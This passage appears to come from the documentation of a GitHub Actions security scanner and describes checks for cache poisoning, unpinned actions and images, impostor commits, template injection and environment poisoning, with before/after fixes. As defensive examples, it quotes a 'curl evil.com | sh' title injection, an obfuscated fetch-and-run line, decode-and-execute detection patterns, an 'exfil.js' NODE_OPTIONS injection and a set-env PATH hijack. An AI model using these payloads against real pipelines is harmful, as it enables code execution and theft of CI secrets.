`workflow_dispatch`, `repository_dispatch`, `delete`, `registry_package`,
`page_build` and `schedule` runs can create or overwrite caches in the
default branch's scope. Any other event that runs on the default branch
(`pull_request_target`, `issue_comment`, `workflow_run`, `discussion`, ...)
gets read-only cache access by default
([GitHub docs](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching#cache-access-for-low-trust-workflow-triggers)).

Declaring `cache-mode: write` or `cache-mode: write-only`, on the job or on
the workflow,
[lifts that restriction](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching#bypassing-the-default-untrusted-trigger-cache-restriction).
Code running in such a run (a comment body, a pull request's head, an
upstream run's artifact) can then write caches that every default-branch run
restores, release and publish jobs included.

```yaml
# ❌ before — an issue_comment job allowed to write the default branch's caches
on:
  issue_comment:
jobs:
  triage:
    cache-mode: write
    runs-on: ubuntu-latest
    steps:
      - uses: actions/setup-node@v4
        with:
          cache: npm
```

```yaml
# ✅ after — read-only, GitHub's default for this trigger
on:
  issue_comment:
jobs:
  triage:
    cache-mode: read
    runs-on: ubuntu-latest
    steps:
      - uses: actions/setup-node@v4
        with:
          cache: npm
```

Keep the cache maintained by a trusted workflow instead, for example one
triggered by `push` on the default branch.

- **Safe triggers.** GitHub's seven trusted triggers, plus `pull_request`,
  `pull_request_review`, `pull_request_review_comment`, `release` and
  `merge_group`: those never run on the default branch and write only their
  own ref's scope, which no default-branch run reads.
- **Effective `cache-mode`.** The job's own value, else its workflow's. A
  job in a reusable workflow (`workflow_call`) runs under its callers'
  events.
- **Expressions.** GitHub accepts an expression in `cache-mode` only when it
  reads no context (`${{ 'write' }}` runs; `${{ github.event_name == ... }}`,
  `vars.*` or `inputs.*` make the workflow file invalid), so the value is the
  same on every run. An expression quoting `write` or `write-only` counts as
  a write grant.
- No `cache-mode` at all is silent: GitHub's default for a low-trust event
  is read.

**Config.** A workflow or a job you have reviewed (for example one that runs
no untrusted code) can be exempted to accept the risk. An exempted job is
skipped by the check but listed in the output as accepted risk, under
`Exempted by configuration`, so the exemption never hides it.

```yaml
untrustedTriggersMustNotWriteCache:
  enabled: true
  exemptWorkflows:      # workflow file names (globs)
    - triage.yml
  exemptJobs:           # '<workflow>/<job>' (globs)
    - 'bot/warm-cache'
```

`releaseWorkflowsMustNotRestoreUntrustedCache`, the previous name of this
control, is ignored with a warning. Run `plumber config migrate` to rename it.

When an Actions policy blocks `pull_request_target`, a finding that depends on it drops to low, keeps its place in the report and anchors no attack path; the note reads `pull_request_target is blocked by an Actions policy (<evidence>)`. Reading the policies needs admin rights; details in [ISSUE-804](#issue-804--pull-request-target-with-head-checkout). It applies when every risky trigger of the job, its own or one inherited from a caller, is blocked.

---

## ISSUE-706 — `dockerfile-unpinned-base`

**Severity:** `medium` • **Control:** `dockerfilesMustPinBaseImageByDigest`

A repository Dockerfile uses `FROM image:tag` without an immutable
`@sha256:…` digest. Tags are mutable at the registry level: an
attacker who compromises the registry — or the image maintainer —
can re-push the same tag to point at a different layer, silently
injecting code into every subsequent build. Digest pinning is the
single control that neutralises this vector.

```dockerfile
# ❌ before — tag can be re-pushed under your feet
FROM alpine:3.20
```

```dockerfile
# ✅ after — digest pin, immutable
FROM alpine:3.20@sha256:b7d40c02c23be0ca99da3a0e5e8bd2f0a0a2b3a0e5e8bd2f0a0a2b3a0e5e8bd2
```

`docker inspect --format='{{index .RepoDigests 0}}' alpine:3.20`
prints the digest for the tag you just pulled. Automate refresh
with Dependabot (`package-ecosystem: docker`) or Renovate
(`pinDigests: true`) so the pin stays current.

---

## ISSUE-713 — `action-authorized-sources`

**Severity:** `high` • **Control:** `githubActionMustComeFromAuthorizedSources`

A workflow references an action whose source is not authorized. Every
third-party action runs inside the caller workflow with its token and
secrets, so an unvetted owner is a direct supply-chain entry point —
the vector behind the tj-actions/changed-files compromise
(CVE-2025-30066). Restricting actions to a vetted set shrinks that
surface.

An action is **trusted** when any of these hold:

- `trustGithubOfficialActions` (default `true`) covers `actions/*` and
  `github/*`, the first-party owners every workflow already trusts,
  whatever the case of the owner.
- `trustSameOrgActions` (default `true`) covers actions whose owner is
  the same org/user as the scanned repository — an org's own actions are
  inside its trust boundary. Owner match is case-insensitive; it abstains
  when the scanned repo's owner is unknown.
- its `owner/repo` matches an entry in `trustedGithubActions` — either
  an exact `owner/repo` or an `owner/*` whole-org wildcard, matched
  case-insensitively.
- `minimumStars` is set and the action's upstream repository has at
  least that many stars. This catches the rename/re-creation squat
  where a once-trusted name is re-registered with no history. It needs
  GitHub API access; when the star count cannot be resolved the
  reference falls back to the allowlist rather than being flagged on
  missing data.

Local actions (`./…`) and docker-image refs (`docker://…`) are always
exempt. Job-level reusable-workflow calls are checked too, but only
against the official-owner and allowlist rules (they carry no star
metadata).

```yaml
# ❌ before — action from an unvetted third-party owner
- uses: random-dev/handy-action@v1
```

```yaml
# ✅ after — official, allowlisted, or popular enough to trust
- uses: actions/checkout@v4
- uses: mycompany/internal-action@v2   # via trustedGithubActions: [mycompany/*]
```

An action that is not pinned by commit SHA and also fails this rule
anchors its attack path at the dependency ceiling (High) rather than
the pinning-only one (Medium): nobody vetted the source, so a
compromise is more likely. A first-party install script (fetched from
the scanned repository's own owner or domain) or a sibling
organisation's redirected action reads as an insider instead, held at
the Medium ceiling and named by that owner in the path's `So` line,
never by the generic "if this action is compromised" wording an
outside source gets.

**Config.**

```yaml
githubActionMustComeFromAuthorizedSources:
  enabled: true
  trustGithubOfficialActions: true
  trustSameOrgActions: true
  minimumStars: 0
  trustedGithubActions:
    - mycompany/*
    - jdx/mise-action
```

**Nested references.** A reference pulled in by a composite action or
by a workflow called in another repository is judged like a direct one,
at the same severity. Its message ends its finding part with
`pulled in via <outer> > ...` (the chain, outermost first), and its
link points at the line of the container that declares it, while the
finding's location stays the workflow step that pulls the chain in.
The official-owner, same-org, allowlist and local exemptions apply to
the reference itself: a trusted composite is exempt, the third-party
action it pulls in is judged. The fix is on the outermost action:
replace it with one whose chain only pulls authorized sources, vendor
the chain into `./.github/actions/` and replace the reference there, or
ask the container's maintainer to depend on authorized sources.
The message closes on this fix in place of the direct one, the GitLab
SAST solution gives it in full, and the SARIF result names the
container line at the end of its message, linked to the file on GitHub
(its one location stays the workflow step: Code Scanning rejects an
upload that points outside the repository).

---

## ISSUE-702 — `action-archived-repo`

**Severity:** `high` _(API)_ • **Control:** `actionsMustNotBeArchived`

The upstream repository hosting the action is archived. No more
security patches, no more compatibility updates — every existing CVE
stays open forever. Pinning by SHA does not help: a stray push by the
last maintainer is still possible.

```yaml
# ❌ before — action hosted in an archived repo
- uses: some-abandoned-org/stale-helper@v1
```

```yaml
# ✅ after — audited, maintained fork (or inline the step)
- uses: my-org/stale-helper@17d1c24…  # v1.2.1 — fork audited 2026-04
```

---

## ISSUE-707 — `impostor-commit`

**Severity:** `critical` _(API)_ • **Control:** `actionRefsMustExistUpstream`

The SHA the workflow pins does not exist in the action's upstream
repository. Two possible roots:

1. A typo — the runner silently falls back to the default branch.
2. A commit that was removed or never pushed to the upstream repo, so
   the pin resolves nowhere.

Either way, the review trusted a SHA the repository never approved.

Fires only when the GitHub API confirms the commit is absent from a
repository Plumber can read. A SHA it could not verify (private/missing
repo, rate limit, network error) stays silent, so a valid pin is never
flagged.

This does not detect a fork-network impostor commit (one pushed to a
fork of the upstream repo). GitHub serves those with HTTP 200 from the
parent, so they read as present; the control flags only SHAs the API
reports as absent. An annotated tag object pushed only to a fork is
covered by the same blind spot, for the same reason.

A pin may also name the SHA of an annotated tag *object* rather than
the commit that tag points at (what `git rev-parse v1.2.3` returns
without `^{commit}`). Those pins are immutable and resolve in GitHub
Actions, so Plumber dereferences them through
`repos/<owner>/<repo>/git/tags/<sha>` and confirms the target commit in
the same repository before deciding. Only a SHA that is neither a
commit nor a resolvable tag object upstream is reported.

Job-level reusable-workflow refs (`jobs.<id>.uses`) are not yet
covered: the collector does not enrich them with API metadata for any
metadata control (the same gap affects the archived, known-CVE, and
ref-confusion rules). Extending all four together is tracked upstream.

```yaml
# ❌ before — SHA does not resolve in actions/checkout
- uses: actions/checkout@deadbeefdeadbeefdeadbeefdeadbeefdeadbeef
```

```yaml
# ✅ after — verify with `gh api repos/<owner>/<repo>/commits/<sha>`
#          (an annotated tag object answers 422 there; use
#           `gh api repos/<owner>/<repo>/git/tags/<sha>` for those)
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
```

---

## ISSUE-708 — `ref-version-mismatch`

**Severity:** `medium` _(API)_ • **Control:** `actionPinCommentsMustMatchSha`

The `# vX.Y.Z` comment trailing a SHA-pinned `uses:` names a version
that does not match the SHA. Reviewers scan diffs and trust the
annotation — a silent downgrade slips through unnoticed.

```yaml
# ❌ before — SHA resolves to v3.5.0 but the comment lies
- uses: actions/checkout@8e5e7e5ab8b370d6c329ec480221332ada57f0ab # v4.1.0
```

```yaml
# ✅ after — SHA and comment aligned
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
```

---

## ISSUE-709 — `stale-action-ref`

**Severity:** `low` _(API)_ • **Control:** `actionPinsMustNotBeStale`

The pinned SHA is behind the latest upstream release. The pin still
works, but it misses the security fixes, dependency bumps and runtime
compatibility changes shipped since.

```yaml
# ❌ before — pin is 14 months behind latest
- uses: actions/checkout@72f2cec99f417b1a1c5e2e88945068983b7965f9 # v4.1.1
```

```yaml
# ✅ after — latest release, handled by Dependabot
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.1.7
```

Configure Dependabot with `version-update-strategy: sha-and-version`
to automate the upgrade loop.

---

## ISSUE-712 — `release-workflow-unsigned`

**Severity:** `medium` • **Control:** `releaseWorkflowsMustSignArtefacts`

A release or publish job produces artefacts without any signing
step. Consumers pulling the release then have no cryptographic
handle to verify the artefact was built by the expected pipeline
rather than tampered with along the way (cache poisoning,
compromised runner, repository takeover).

```yaml
# ❌ before — release without signing
name: Release
on: [release]

jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: make dist
      - uses: softprops/action-gh-release@v2
        with:
          files: dist/*
```

```yaml
# ✅ after — cosign signs each artefact, .sig published alongside
name: Release
on: [release]

jobs:
  publish:
    runs-on: ubuntu-latest
    permissions:
      id-token: write
      contents: write
    steps:
      - uses: actions/checkout@v4
      - uses: sigstore/cosign-installer@v3
      - run: make dist
      - run: cosign sign-blob --yes dist/release.tar.gz > dist/release.tar.gz.sig
      - uses: softprops/action-gh-release@v2
        with:
          files: |
            dist/release.tar.gz
            dist/release.tar.gz.sig
```

OIDC-based publish actions with built-in provenance
(`pypa/gh-action-pypi-publish` with trusted publishing,
`npm publish --provenance`) are considered self-signing and stay
silent.

---

## ISSUE-402 — `ref-confusion`

**Severity:** `medium` _(API)_ • **Control:** `externalRefsMustNotCollide`

The action's ref resolves upstream as **both a tag and a branch**
(classic case: a tag `v1` kept alongside a long-lived `v1` branch).
GitHub Actions resolves tags first, so the reference works today,
but a later rename / tag deletion / workflow typo silently switches
the binding. The reviewer cannot tell from the YAML alone which
revision will run.

```yaml
# ❌ before — `v1` exists as both a tag AND a branch on the action repo
- uses: some-org/widget@v1
```

```yaml
# ✅ after — 40-char SHA, unambiguous
- uses: some-org/widget@a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0 # v1.0.3
```

Alternative: ask the action maintainer to drop either the tag or
the branch. Keeping both is a supply-chain landmine for every
caller.

When the workflow lockfile (`.github/workflows/actions.lock`) locks
a step's own reference for the workflow that uses it, and the tag
and the branch point to different commits, nothing can switch: the
runner refuses the entry at job setup ("Lockfile ref `v1` for
`some-org/widget` is ambiguous: a branch and a tag with that name
point to different commits"), and no step of the job runs
([test/2026-12-18-lockfile-ambiguous-ref](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/tree/test/2026-12-18-lockfile-ambiguous-ref)).
The finding is then `low` and says the job does not start. The job
counts as one that cannot run, so no finding in it starts or
extends an attack path. Pinning the commit SHA does not clear it there:
`gh actions-lock` writes the tag back. Until the maintainer drops
one of the two names, keep the workflow out of the lockfile and pin
the reference on its commit SHA.

---

## ISSUE-703 — `known-vulnerable-action`

**Severity:** `critical` _(API)_ • **Control:** `actionsMustNotCarryKnownCVEs`

At least one published entry in the GitHub Advisory Database
(`ecosystem=actions`) mentions this action. Running a workflow on a
known-vulnerable release inherits the published vulnerability class
(RCE, secret exfiltration, privilege escalation). Real-world
examples: tj-actions/changed-files (CVE-2025-30066), unpatched
releases of `actions/artifact`.

The finding message carries the full advisory URL for every GHSA
identifier it matched, so the terminal renderer turns each entry
into a clickable link:

```text
CRIT  [ISSUE-703] job "build" references "tj-actions/changed-files@v45" —
       published advisories: GHSA-mrrh-fwg8-r2c3 (https://github.com/advisories/GHSA-mrrh-fwg8-r2c3)
   ↳ at .github/workflows/ci.yml:28
   ↳ docs: https://getplumber.io/docs/cli/issues/ISSUE-703
```

```yaml
# ❌ before — version carrying GHSA-xxxx-xxxx-xxxx
- uses: tj-actions/changed-files@v45.0.0
```

```yaml
# ✅ after — upgrade past the fixed-in version, SHA-pinned
- uses: tj-actions/changed-files@<fixed-sha> # v46.0.1 or later
```

**How the version check decides what to flag.** Exact tags (`@v45.2.0`)
and SHA-resolved versions are point-checked against each advisory's
`vulnerable_version_range`. Moving partial tags (`@v45`, `@v45.2`) are
span-checked across the whole release series they can float across, so
a partial tag fires only when the **entire** span is vulnerable — `@v4`
floating to `v4.3.0` does not match an advisory covering
`>= 4.0.0, < 4.1.3`. SHA pins are resolved through the repo's tag list
to the most specific tag that points at the commit, so a moving major
alias never shadows the exact release.

Tip: `gh api "/advisories?ecosystem=actions&affects=tj-actions/changed-files"`
lists every advisory known for an action, with the `vulnerable_version_range`
and `patched_versions` fields.

---

## ISSUE-711 — `superfluous-action`

**Severity:** `low` • **Control:** `actionsMustNotDuplicateRunnerBuiltins`

The workflow reaches for a third-party wrapper that duplicates
functionality already on the runner: `peter-evans/create-pull-request`
around `gh pr create`, `nick-invision/retry` around a three-line
bash retry loop, `mikefarah/yq-action` around the `yq` binary
already on `ubuntu-latest`. Each link is an extra supply-chain
dependency for zero capability gain.

```yaml
# ❌ before
- uses: peter-evans/create-pull-request@v6
  with:
    title: automated
    commit-message: bump
```

```yaml
# ✅ after — `gh` does the job, one less dependency
- env:
    GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}
  run: |
    git checkout -b automated
    git commit -am "bump"
    git push -u origin automated
    gh pr create --title automated --body ""
```

The curated list (conservative by design) tracks the most common
offenders; complex actions like `actions/cache` or `setup-<lang>`
stay off it because they do enough real work to justify the
dependency.

---

## ISSUE-715 — `action-obfuscated-remote-exec`

**Severity:** `critical` • **Control:** `actionsMustNotExecuteMutableRemoteCode`

The action's own source decodes and then executes code: `base64 -d | sh`,
`eval "$(… | base64 -d)"`, `eval(atob(…))`, `new Function(atob(x))`, a
hex/`xxd` decode piped to a shell. No legitimate action needs to hide what
it runs at runtime, so obfuscation-then-execute is the strongest signal
Plumber emits, regardless of host, ref, or encoding.

```yaml
# ❌ before — inside the action's own action.yml
runs:
  using: composite
  steps:
    - shell: bash
      run: eval "$(curl -sL https://example.com/p | base64 -d)"
```

```yaml
# ✅ after — explicit, pinned, checksum-verified
runs:
  using: composite
  steps:
    - shell: bash
      run: |
        curl -sSLo tool.tar.gz https://example.com/tool/v1.2.3/tool.tar.gz
        echo "a1b2c3…  tool.tar.gz" | sha256sum -c -
        tar xzf tool.tar.gz && ./tool
```

This deliberately does not chase every possible encoding, which is an
unbounded space. It flags the act of hiding, which is what makes a clean
result meaningful.

---

## ISSUE-714 — `action-mutable-remote-exec`

**Severity:** `high` • **Control:** `actionsMustNotExecuteMutableRemoteCode`

The action's own source fetches and executes a script from a **moving ref**
(a branch such as `main`, not a tag or SHA) of another repository at
runtime, without verifying the download against a checksum.

**Pinning the action by commit SHA does not reach this.** The fetched code
can change with nothing committed where your pin can see it, so a
compromise or retag of that upstream branch runs arbitrary code in your job
with its token and secrets. The canonical example is `anchore/scan-action`,
which fetches `raw.githubusercontent.com/anchore/grype/main/install.sh` and
runs it.

```yaml
# ❌ before — SHA-pinned, and still exposed
- uses: anchore/scan-action@abc123…   # the action itself curl|sh's a branch
```

```yaml
# ✅ after — install the tool yourself, pinned and verified
- run: |
    curl -sSLo grype.tar.gz \
      https://github.com/anchore/grype/releases/download/v0.116.0/grype_0.116.0_linux_amd64.tar.gz
    echo "40aff724…  grype.tar.gz" | sha256sum -c -
    tar xzf grype.tar.gz && ./grype .
```

A fetch that already verifies a pinned checksum is content-pinned and is
not flagged. This is a static, text-level match on the action's source: it
catches the in-the-open shape, not an author who deliberately hides the
fetch (that is ISSUE-715). A clean result asserts "no known pattern seen",
not "safe".

A SHA-pinned action this rule flags anchors no path at all when its
own download never actually runs: a preinstalled-tool check that
fires on the job's own hosted runner image, or a download the action
itself verifies against a pinned digest. When the fetch does run and
is unguarded and unverified, the path's actor names the actual host
the code comes from ("if raw.githubusercontent.com is compromised"),
unless that host is the scanned repository's own, in which case it
reads as an insider instead, held at the Medium ceiling.

When a preinstalled-tool check is what stops the download
(`if ! command -v rustup` in `dtolnay/rust-toolchain`, on an image that
ships rustup), the finding is reported at `low`, with a note naming the
tool. When Plumber cannot tell that the check fires (a self-hosted or larger
runner, a `${{ matrix.os }}` label, a job that runs in a container, a check
on a file path the image is not known to install) or the image does not ship
the tool, the finding starts an attack path as usual. An action with several
such downloads needs every tool to be there. A check combined with another
condition (`if ! command -v helm || [ "$FORCE" = true ]`) does not count.

---

## ISSUE-716 — `action-source-unverifiable`

**Severity:** `low` • **Control:** `actionsMustNotExecuteMutableRemoteCode`

Plumber could not fetch the action's own source (network error, API rate
limit, GitHub Enterprise Server host, private repo, or a Docker-image
action) so it could not confirm whether the action fetches mutable remote
code at runtime.

This is surfaced as an explicit could-not-verify finding rather than a
silent pass. A silent pass would let the same repository score differently
across CI environments and would over-claim safety on an unchecked
dependency.

Re-run where the action source is reachable (authenticated token, network
access) for a definitive result, or vendor the action so its source is
local and auditable. The finding is informational: it flags an unchecked
dependency, not a confirmed problem. Note that `--fail-warnings` turns
could-not-verify results into exit code 3.

First-party `actions/*` and `github/*` are never source-scanned.

---

## ISSUE-718 — `workflow-lockfile-missing-reference`

**Severity:** `medium` • **Control:** `workflowLockfileMustListReferences`

The workflow lockfile (`.github/workflows/actions.lock`) lists the
workflow under `workflows:`, and its entry misses a remote action the
workflow uses. The runner requires every one of them, and what it
refuses depends on where the `uses:` is written:

| Where the reference is | What the runner does |
|---|---|
| A step of the workflow | refuses the whole run at startup: `Invalid lockfile: The lockfile is missing` the reference, even when `dependencies:` has an entry for it, and under a `[]` entry too |
| A step of a `./` or `$/` composite of the repository | runs the earlier steps, then fails the composite's step: `lockfile missing pin for` the reference |
| A step of a `$/` composite under a `[]` entry | nothing: the job gets no lockfile at runtime and the action runs at its live ref |

`gh actions-lock` cannot list what a `./` composite uses, so a `./`
composite fails in a listed workflow unless every remote action it calls
is also one the workflow uses directly.
The reference never runs unlocked: the run or the step fails. The way
out that breaks nothing, removing the workflow from the lockfile, runs
every action of it at its live ref, which ISSUE-701 then reports. When a
reference of the workflow itself is missing, every job of the workflow
counts as unable to run ("lockfile missing …"), so no attack path starts
in it.

Run `gh actions-lock` to add the reference to the workflow's entry. For
a `./` composite the workflow calls, run
`gh actions-lock --migrate-local-actions`: it rewrites `uses: ./…` to
`uses: $/…`, which the lockfile covers. The flag rewrites workflows only.
For a `./` written inside a composite's `action.yml`, gh actions-lock
v0.5.0 stops and asks for the `$/` form there, so the finding names the
reference to change by hand.

The behavior comes from
[test/2026-12-18-lockfile-local-actions](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/tree/test/2026-12-18-lockfile-local-actions)
(runs [50313074114](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/actions/runs/50313074114),
[50313071566](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/actions/runs/50313071566),
[50313443673](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/actions/runs/50313443673),
[50313296058](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/actions/runs/50313296058) and
[50321324049](https://github.com/getplumber-examples/github-actions-miscellaneous-knowledge/actions/runs/50321324049)). Plumber reads
the files only, with no API call.

---

## ISSUE-207 — `template-injection`

**Severity:** `critical` • **Control:** `workflowMustNotInjectUserInputInScripts`

A `run:` shell script interpolates an attacker-controlled **free-text**
`github` field directly. The expression value is pasted in by GitHub
**before** the shell parses the command, so a PR title crafted as
`"; curl evil.com | sh #` becomes a shell command with the base repo's
secrets.

The check fires only on the genuinely injectable subfields — the ones a
PR author, issue/comment author, or fork owner controls as free text:

- titles and bodies (`*.title`, `*.body` on issue / pull_request /
  comment / review / discussion)
- branch / ref names (`github.head_ref`, `head.ref`, `head.label`,
  `head_branch`, `default_branch`)
- commit messages (`*.message`)
- repository metadata on the attacker's fork (`*.description`,
  `*.homepage`)
- author / committer identity (`author.name`, `author.email`,
  `committer.name`, `committer.email`)
- GitHub Pages page names (`page_name`)

Numeric, boolean, enum and SHA fields (`pull_request.number`,
`*.commits`, `head.repo.fork`, `event_name`, `author_association`,
`*.sha`, `github.repository`) are deliberately **not** flagged — they
cannot carry an injection payload, and flagging them drowns the real
signal in false positives.

```yaml
# ❌ before — PR title is pasted straight into the shell
- run: echo "Title is ${{ github.event.pull_request.title }}"
```

```yaml
# ✅ after — env: binding, shell expansion quotes the value
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title is $TITLE"
```

An expression that can only expand to `true` or `false` is not flagged
either: a comparison (`==`, `!=`, `<`, `>`, `<=`, `>=`), a `!`
negation, a `contains()` / `startsWith()` / `endsWith()` call, or an
`&&` / `||` combination of only those. A field on the left of `&&` is
not flagged either: `&&` expands to its left operand only when that is
empty. The check still fires when the field is the right operand of
`&&` or an operand of `||`:

```yaml
# not flagged: the script only ever sees true or false
- run: echo "approve=${{ github.event.comment.body == '/approve' }}" >> "$GITHUB_OUTPUT"
# not flagged: the script only ever sees yes or no
- run: echo "${{ github.event.comment.body && 'yes' || 'no' }}"
# flagged: || expands to the comment body when the comparison is false
- run: echo "${{ github.event.comment.body == '/approve' || github.event.comment.body }}"
```

When an Actions policy blocks `pull_request_target`, a finding that depends on it drops to low, keeps its place in the report and anchors no attack path; the note reads `pull_request_target is blocked by an Actions policy (<evidence>)`. Reading the policies needs admin rights; details in [ISSUE-804](#issue-804--pull-request-target-with-head-checkout).

---

## ISSUE-208 — `insecure-commands`

**Severity:** `high` • **Control:** `workflowMustNotReEnableInsecureCommands`

`ACTIONS_ALLOW_UNSECURE_COMMANDS: true` re-enables the deprecated
`::set-env::` / `::add-path::` workflow commands disabled after
CVE-2020-15228. Any log line the attacker can influence rewrites the
running job's environment and PATH.

```yaml
# ❌ before
jobs:
  build:
    env:
      ACTIONS_ALLOW_UNSECURE_COMMANDS: "true"
    steps:
      - run: echo "::set-env name=PATH::/opt/attack:$PATH"
```

```yaml
# ✅ after — validated writes through $GITHUB_ENV / $GITHUB_PATH
jobs:
  build:
    steps:
      - run: echo "BUILD_MODE=release" >> "$GITHUB_ENV"
```

---

## ISSUE-209 — `github-env-injection`

**Severity:** `high` • **Control:** `workflowMustNotWriteUntrustedContentToGitHubEnv`

Attacker-controlled content reaches `$GITHUB_ENV` or `$GITHUB_PATH`.
Those files are sticky: every following step inherits the variables and
PATH entries they define. Injecting `NODE_OPTIONS=--require=./exfil.js`
hijacks every later Node invocation; front-loading a directory onto
`$GITHUB_PATH` shadows a real binary. Two shapes are flagged. As for
ISSUE-207, an expression that expands to `true` or `false` (a comparison,
`!`, `contains()` and the like) is not untrusted content, and neither is
a field on the left of `&&`.

**Direct.** The untrusted expression and the redirect are on the same
`run:` line.

```yaml
# ❌ before
- run: echo "PR_TITLE=${{ github.event.pull_request.title }}" >> "$GITHUB_ENV"
```

```yaml
# ✅ after — env: binding keeps the template off the redirect line
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR_TITLE=$TITLE" >> "$GITHUB_ENV"
```

**Env-bound.** This is the case [ISSUE-207](#issue-207--template-injection)
cannot see: the `env:` binding shell-escapes the value, so there is no
command injection, but it does not stop env / PATH poisoning. Binding
does **not** make these safe:

- a multiline value (`*.body`, `*.message`) written to `$GITHUB_ENV` —
  the newline survives the variable and opens a second `KEY=value` line;
- **any** controlled value written to `$GITHUB_PATH` — the value is a
  directory the attacker can plant a binary in.

```yaml
# ❌ before — env: binding does NOT protect these
- env:
    BODY: ${{ github.event.issue.body }}
  run: echo "NOTE=$BODY" >> "$GITHUB_ENV"     # newline opens a 2nd var
- env:
    REF: ${{ github.head_ref }}
  run: echo "$REF" >> "$GITHUB_PATH"          # attacker-named PATH dir
```

```yaml
# ✅ after — neutralise the newline (base64 / toJSON) or pin the value
- env:
    BODY: ${{ github.event.issue.body }}
  run: echo "NOTE=$(printf '%s' "$BODY" | base64 -w0)" >> "$GITHUB_ENV"
- run: echo "/opt/tools/bin" >> "$GITHUB_PATH"   # not attacker-derived
```

A single-line value (title, ref) written to `$GITHUB_ENV` stays silent:
with no newline it cannot open a second variable line. `toJSON(...)`
also neutralises the newline and stays silent.

When an Actions policy blocks `pull_request_target`, a finding that depends on it drops to low, keeps its place in the report and anchors no attack path; the note reads `pull_request_target is blocked by an Actions policy (<evidence>)`. Reading the policies needs admin rights; details in [ISSUE-804](#issue-804--pull-request-target-with-head-checkout).

---

## ISSUE-210 — `bot-conditions`

**Severity:** `high` • **Control:** `workflowMustNotTrustSpoofableActorChecks`

An `if:` guard tests `github.actor`, `github.triggering_actor`,
`github.event.sender.login`, etc. Those fields reflect whoever opened
the PR — spoofable by a fork with a crafted login. The gate the
author believes is in place does not stop a determined attacker.

```yaml
# ❌ before — spoofable bot check
jobs:
  auto-merge:
    if: github.actor == 'dependabot[bot]'
    runs-on: ubuntu-latest
    steps:
      - run: gh pr merge --auto --squash "$PR_URL"
```

```yaml
# ✅ after — environment-gated approval path
jobs:
  auto-merge:
    environment: dependabot-auto-merge   # required reviewers on the env
    runs-on: ubuntu-latest
    steps:
      - run: gh pr merge --auto --squash "$PR_URL"
```

---

## ISSUE-211 — `unsound-condition`

**Severity:** `medium` • **Control:** `workflowConditionsMustBeSound`

A tautology (`always() || …`, `true == true`) or a contradiction
(`false && …`) in an `if:`. The gate the author thought they installed
is silently absent — the job runs unconditionally (tautology) or never
(contradiction).

```yaml
# ❌ before — always() short-circuits the OR
jobs:
  deploy:
    if: always() || github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh
```

```yaml
# ✅ after — the actual gate
jobs:
  deploy:
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh
```

---

## ISSUE-212 — `unsound-contains`

**Severity:** `medium` • **Control:** `workflowContainsCallsMustBeSound`

`contains(literal, expression)` inverts the built-in's signature.
`contains('main', github.ref)` never matches because `'main'` does not
contain `refs/heads/main` — the gate stays closed while the reviewer
reads the reverse.

```yaml
# ❌ before
if: contains('main', github.ref)
```

```yaml
# ✅ after — haystack first, needle second
if: contains(github.ref, 'refs/heads/main')

# ✅✅ explicit allow-list — clearest
if: contains(fromJSON('["main", "release"]'), github.ref_name)
```

---

## ISSUE-213 — `unsafe-github-context-dump`

**Severity:** `high` • **Control:** `workflowMustNotExportEntireGitHubContext`

A `run:` script, env binding or action input serialises the whole
`github` context (or `github.event`) via `toJson(...)`. The
resulting JSON carries every user-controllable field GitHub exposes
— PR title, issue body, fork branch name, commit message —
bundled together. A single `echo $JSON` downstream leaks the full
attack surface, and passing the blob to a third-party action hands
it the same surface as input.

```yaml
# ❌ before — every github.event field ends up in PAYLOAD
jobs:
  report:
    env:
      PAYLOAD: ${{ toJson(github.event) }}
    steps:
      - run: echo "$PAYLOAD" > /tmp/event.json
```

```yaml
# ✅ after — name the specific fields you need
jobs:
  report:
    env:
      PR_NUMBER: ${{ github.event.pull_request.number }}
      PR_AUTHOR: ${{ github.event.pull_request.user.login }}
    steps:
      - run: jq -n --arg n "$PR_NUMBER" --arg a "$PR_AUTHOR" '{number:$n,author:$a}' > /tmp/event.json
```

Same risk class as ISSUE-207 template-injection, but the dump form
is worse: one line leaks the whole field set rather than one
field.

When an Actions policy blocks `pull_request_target`, a finding that depends on it drops to low, keeps its place in the report and anchors no attack path; the note reads `pull_request_target is blocked by an Actions policy (<evidence>)`. Reading the policies needs admin rights; details in [ISSUE-804](#issue-804--pull-request-target-with-head-checkout).

---

## ISSUE-214 — `unpinned-package-install`

**Severity:** `medium` • **Control:** `workflowMustPinPackageInstalls`

A `run:` step invokes `pip install PKG` or `npm install PKG`
without pinning a version and without a lockfile install. Every
run then resolves whatever is latest on the registry at execution
time — a window exploited repeatedly by typosquat and maintainer-
account compromise attacks.

```yaml
# ❌ before
- run: pip install requests
- run: npm install react
```

```yaml
# ✅ after — lockfile install + inline pin where needed
- run: pip install -r requirements.txt
- run: npm ci
- run: pip install 'pytest==8.3.3'
- run: npm install react@18.3.1
```

Lockfile-based installs (`npm ci`, `pip install -r requirements.txt --require-hashes`)
combine with Dependabot to keep runs reproducible AND fresh.

---

## ISSUE-215 — `template-injection-vars`

**Severity:** `low` • **Control:** `workflowMustNotInjectVarsInScripts`

Same shape as ISSUE-207 template-injection but sourced from
maintainer-adjacent values rather than PR-author input. Three kinds
are flagged:

- `${{ vars.* }}` — repo / org / environment variables set by
  maintainers. Exploitable on a compromised maintainer account or a
  misconfigured org-level variable.
- `${{ inputs.* }}` — inputs to a reusable workflow. When the
  caller proxies `github.event.*` into an input, the surface flips
  to PR-author-controlled.
